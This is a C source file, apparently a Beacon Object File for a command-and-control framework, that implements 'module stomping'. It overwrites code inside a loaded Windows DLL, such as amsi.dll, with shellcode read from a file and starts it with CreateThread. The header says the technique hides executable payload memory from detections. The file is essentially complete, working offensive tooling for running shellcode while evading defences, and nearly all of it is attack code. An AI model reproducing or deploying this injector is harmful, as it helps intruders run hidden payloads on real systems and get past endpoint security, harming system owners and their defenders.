/*
 * bof-module-stomping <module> <shellcode-file> [offset]
 *
 * Overwrite code inside an already-loaded (or newly loaded) module with raw
 * x64 shellcode and start it with CreateThread.  This is the classic
 * "module stomping" primitive: the executable memory is backed by a
 * legitimate image, so naive private-RWX detections do not see it.
 *
 * `module` is a DLL name or full path (e.g. amsi.dll, chakra.dll,
 * C:\Windows\System32\dbghelp.dll).  `offset` is a hex file offset/RVA into
 * the module, default 0x1000.
 *
 * The original bytes are NOT restored: the module stays patched until the
 * process exits, which can destabilise the host.  Prefer a rarely used DLL
 * and test on a lab host.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static unsigned long parse_offset(const char *s)
{
    unsigned long v = 0;
    int i = 0;

    if (!s) return 0x1000;
    if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) i = 2;
    for (; s[i]; i++) {
        int h = bof_hexval((unsigned char)s[i]);
        if (h < 0) break;
        v = (v << 4) | (unsigned long)h;
    }
    return v;
}

void go(char *args, int alen)
{
    datap parser;
    char *module, *path, *offarg = "";
    int mlen = 0, plen = 0, olen = 0;
    HMODULE mod;
    MODULEINFO info;
    unsigned char *data = NULL;
    unsigned int size = 0;
    unsigned long off;
    DWORD old = 0, tid = 0;
    HANDLE th;
    LPVOID target;

    BeaconDataParse(&parser, args, alen);
    module = BeaconDataExtract(&parser, &mlen);
    path   = BeaconDataExtract(&parser, &plen);
    offarg = BeaconDataExtract(&parser, &olen);
    if (!module || !module[0] || !path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: module-stomping <module> <shellcode-file> [offset-hex]\n");
        return;
    }

    off = parse_offset(offarg);

    if (bof_read_file(path, &data, &size) != 0) {
        bof_error_text("shellcode", "cannot read the payload file");
        return;
    }
    if (size < 16) {
        BeaconPrintf(CALLBACK_ERROR, "payload is too small (%u bytes)\n", size);
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    mod = KERNEL32$GetModuleHandleA(module);
    if (!mod)
        mod = KERNEL32$LoadLibraryA(module);
    if (!mod) {
        bof_error_win32("GetModuleHandle/LoadLibrary", KERNEL32$GetLastError(),
                        "cannot load the target module");
        bof_error_context("module", module);
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    bof_memzero(&info, sizeof(info));
    if (!PSAPI$GetModuleInformation(KERNEL32$GetCurrentProcess(), mod,
                                    &info, sizeof(info))) {
        bof_error_win32("GetModuleInformation", KERNEL32$GetLastError(),
                        "cannot query the module range");
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    if (off >= info.SizeOfImage || size > info.SizeOfImage - off) {
        BeaconPrintf(CALLBACK_ERROR,
                     "payload does not fit: module size 0x%lx, offset 0x%lx, "
                     "payload %u bytes\n",
                     (unsigned long)info.SizeOfImage, off, size);
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    target = (LPVOID)((unsigned char *)mod + off);

    if (!KERNEL32$VirtualProtect(target, size, PAGE_EXECUTE_READWRITE, &old)) {
        bof_error_win32("VirtualProtect(stomp)", KERNEL32$GetLastError(),
                        "cannot make the module range writable");
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }
    bof_memcpy(target, data, size);
    KERNEL32$VirtualProtect(target, size, old, &old);
    KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(), target, size);
    KERNEL32$VirtualFree(data, 0, MEM_RELEASE);

    BeaconPrintf(CALLBACK_OUTPUT, "================ module stomping ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] module : %s @ %p (size 0x%lx)\n",
                 module, mod, (unsigned long)info.SizeOfImage);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] wrote  : %u byte(s) at %p\n", size, target);

    th = KERNEL32$CreateThread(NULL, 0,
                               (LPTHREAD_START_ROUTINE)target, NULL, 0, &tid);
    if (!th) {
        bof_error_win32("CreateThread(stomp)", KERNEL32$GetLastError(),
                        "cannot start the stomped code");
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] thread %lu started\n", (unsigned long)tid);
    KERNEL32$CloseHandle(th);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[!] module bytes were not restored; the host may become unstable\n");
}
